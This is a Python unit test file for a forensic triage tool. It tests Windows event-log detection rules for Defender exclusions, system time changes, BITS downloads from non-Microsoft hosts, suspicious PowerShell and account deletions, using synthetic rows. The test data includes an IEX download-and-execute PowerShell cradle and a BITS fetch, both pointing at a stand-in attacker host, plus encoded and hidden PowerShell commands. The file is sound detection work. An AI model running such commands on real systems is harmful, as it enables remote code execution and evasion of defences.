"""N12: new eventlog triage rules (Defender exclusion, system time change, BITS to a
non-Microsoft host, suspicious PowerShell, local account deletion). Every row below is
synthetic; nothing here is derived from real case data.
"""

from __future__ import annotations

import unittest

from rapidtriage.core.triage_rules.base import FlagContext, RowView
from rapidtriage.core.triage_rules.eventlog import (
    AccountDeleted,
    BitsNonMicrosoftTransfer,
    DefenderExclusionAdded,
    SuspiciousPowerShell,
    SystemTimeChanged,
)


def eventlog_row(**event_data: object) -> RowView:
    details = {
        "channel": event_data.pop("channel", "microsoft-windows-windows defender/operational"),
        "provider_name": event_data.pop("provider_name", "Microsoft-Windows-Windows Defender"),
        "event_id": event_data.pop("event_id", "5007"),
        "timestamp": event_data.pop("timestamp", "2030-01-01T00:00:00Z"),
        "event_data": event_data,
    }
    return RowView(kind="eventlog", collection="artifacts", source_kind="eventlog", index=0, row={"artifact_type": "eventlog-event", "details": details})


def registry_row(**details: object) -> RowView:
    return RowView(kind="windows-registry", collection="artifacts", source_kind="windows-registry", index=0, row={"artifact_type": "registry-key", "details": details})


class DefenderExclusionAddedTests(unittest.TestCase):
    def test_5007_exclusions_path_is_flagged(self) -> None:
        rule = DefenderExclusionAdded()
        row = eventlog_row(NewValue=r"C:\Users\synth-user\Desktop\Windows Defender\Exclusions\Paths\C:\synth\tool.exe")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertEqual(result.evidence["event_id"], "5007")

    def test_5007_non_exclusion_setting_is_not_flagged(self) -> None:
        rule = DefenderExclusionAdded()
        row = eventlog_row(NewValue="RealTimeProtection=1")
        self.assertIsNone(rule.apply(row, FlagContext()))

    def test_registry_row_under_exclusions_key_is_flagged(self) -> None:
        rule = DefenderExclusionAdded()
        row = registry_row(key_path=r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths", value_name="0", value_data=r"C:\synth\suspicious")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertIn("Exclusions", result.evidence["key_path"])

    def test_registry_row_outside_exclusions_is_not_flagged(self) -> None:
        rule = DefenderExclusionAdded()
        row = registry_row(key_path=r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection", value_name="DisableBehaviorMonitoring", value_data="0")
        self.assertIsNone(rule.apply(row, FlagContext()))

    def test_5007_from_a_different_provider_is_ignored(self) -> None:
        rule = DefenderExclusionAdded()
        row = eventlog_row(provider_name="Some-Other-Provider", NewValue=r"C:\synth\Windows Defender\Exclusions\Paths\x")
        self.assertIsNone(rule.apply(row, FlagContext()))


class SystemTimeChangedTests(unittest.TestCase):
    def test_4616_without_process_name_is_flagged_with_uncertainty_note(self) -> None:
        rule = SystemTimeChanged()
        row = eventlog_row(event_id="4616", channel="security", provider_name="Microsoft-Windows-Security-Auditing", SubjectUserName="synth-user", PreviousTime="2030-01-01T00:00:00Z", NewTime="2029-01-01T00:00:00Z")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertIsNotNone(result.note)
        self.assertIn("확인", result.note)

    def test_4616_from_w32time_is_excluded(self) -> None:
        rule = SystemTimeChanged()
        row = eventlog_row(event_id="4616", channel="security", provider_name="Microsoft-Windows-Security-Auditing", SubjectUserSid="S-1-5-19", ProcessName=r"C:\Windows\System32\svchost.exe")
        self.assertIsNone(rule.apply(row, FlagContext()))

    def test_4616_from_another_process_is_flagged_without_uncertainty_note(self) -> None:
        rule = SystemTimeChanged()
        row = eventlog_row(event_id="4616", channel="security", provider_name="Microsoft-Windows-Security-Auditing", ProcessName=r"C:\synth\clock-tool.exe")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertIsNone(result.note)

    def test_other_event_id_is_ignored(self) -> None:
        rule = SystemTimeChanged()
        row = eventlog_row(event_id="4624", channel="security", provider_name="Microsoft-Windows-Security-Auditing")
        self.assertIsNone(rule.apply(row, FlagContext()))


class BitsNonMicrosoftTransferTests(unittest.TestCase):
    def test_non_microsoft_host_is_flagged(self) -> None:
        rule = BitsNonMicrosoftTransfer()
        row = eventlog_row(event_id="59", channel="microsoft-windows-bits-client/operational", provider_name="Microsoft-Windows-Bits-Client", Url="https://synth-attacker.example/payload.bin")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertEqual(result.evidence["host"], "synth-attacker.example")

    def test_microsoft_update_host_is_allowed(self) -> None:
        rule = BitsNonMicrosoftTransfer()
        row = eventlog_row(event_id="59", channel="microsoft-windows-bits-client/operational", provider_name="Microsoft-Windows-Bits-Client", Url="https://fe2.update.microsoft.com/v6/x")
        self.assertIsNone(rule.apply(row, FlagContext()))

    def test_subdomain_of_allowed_domain_is_allowed(self) -> None:
        rule = BitsNonMicrosoftTransfer()
        row = eventlog_row(event_id="59", channel="microsoft-windows-bits-client/operational", provider_name="Microsoft-Windows-Bits-Client", Url="https://download.windowsupdate.com/x")
        self.assertIsNone(rule.apply(row, FlagContext()))

    def test_non_bits_channel_is_ignored(self) -> None:
        rule = BitsNonMicrosoftTransfer()
        row = eventlog_row(event_id="59", channel="microsoft-windows-security-auditing", provider_name="Microsoft-Windows-Security-Auditing", Url="https://synth-attacker.example/payload.bin")
        self.assertIsNone(rule.apply(row, FlagContext()))


class SuspiciousPowerShellTests(unittest.TestCase):
    def test_4103_encoded_command_is_flagged(self) -> None:
        rule = SuspiciousPowerShell()
        command = "powershell -enc " + "QQBCAEMAZQB2AGkAZABlAG4AYwBlAA==" * 2
        row = eventlog_row(event_id="4103", channel="microsoft-windows-powershell/operational", provider_name="Microsoft-Windows-PowerShell", CommandLine=command)
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertIn("-EncodedCommand/-enc", result.evidence["reasons"])

    def test_400_noninteractive_hidden_is_flagged(self) -> None:
        rule = SuspiciousPowerShell()
        row = eventlog_row(event_id="400", channel="windows powershell", provider_name="PowerShell", HostApplication="powershell.exe -NonInteractive -w hidden -Command synth-task")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertTrue(any("NonInteractive" in reason for reason in result.evidence["reasons"]))

    def test_800_iex_download_url_is_flagged(self) -> None:
        rule = SuspiciousPowerShell()
        row = eventlog_row(event_id="800", channel="windows powershell", provider_name="PowerShell", Payload="IEX (New-Object Net.WebClient).DownloadString('https://synth-attacker.example/stage2.ps1')")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertTrue(any("URL" in reason for reason in result.evidence["reasons"]))

    def test_ordinary_script_block_is_not_flagged(self) -> None:
        rule = SuspiciousPowerShell()
        row = eventlog_row(event_id="4103", channel="microsoft-windows-powershell/operational", provider_name="Microsoft-Windows-PowerShell", CommandLine="Get-Process | Where-Object Name -eq 'synth'")
        self.assertIsNone(rule.apply(row, FlagContext()))

    def test_4104_plain_encoded_command_defers_to_encoded_powershell_rule(self) -> None:
        rule = SuspiciousPowerShell()
        command = "powershell -EncodedCommand " + "QQBCAEMAZQB2AGkAZABlAG4AYwBlAA==" * 2
        row = eventlog_row(event_id="4104", channel="microsoft-windows-powershell/operational", provider_name="Microsoft-Windows-PowerShell", ScriptBlockText=command)
        self.assertIsNone(rule.apply(row, FlagContext()))


class AccountDeletedTests(unittest.TestCase):
    def test_4726_is_flagged(self) -> None:
        rule = AccountDeleted()
        row = eventlog_row(event_id="4726", channel="security", provider_name="Microsoft-Windows-Security-Auditing", TargetUserName="synth-old-account", TargetSid="S-1-5-21-0-0-0-9001", SubjectUserName="synth-admin")
        result = rule.apply(row, FlagContext())
        assert result is not None
        self.assertEqual(result.evidence["target_user_name"], "synth-old-account")
        self.assertEqual(result.evidence["subject_user_name"], "synth-admin")

    def test_other_event_id_is_ignored(self) -> None:
        rule = AccountDeleted()
        row = eventlog_row(event_id="4720", channel="security", provider_name="Microsoft-Windows-Security-Auditing", TargetUserName="synth-new-account")
        self.assertIsNone(rule.apply(row, FlagContext()))


if __name__ == "__main__":
    unittest.main()
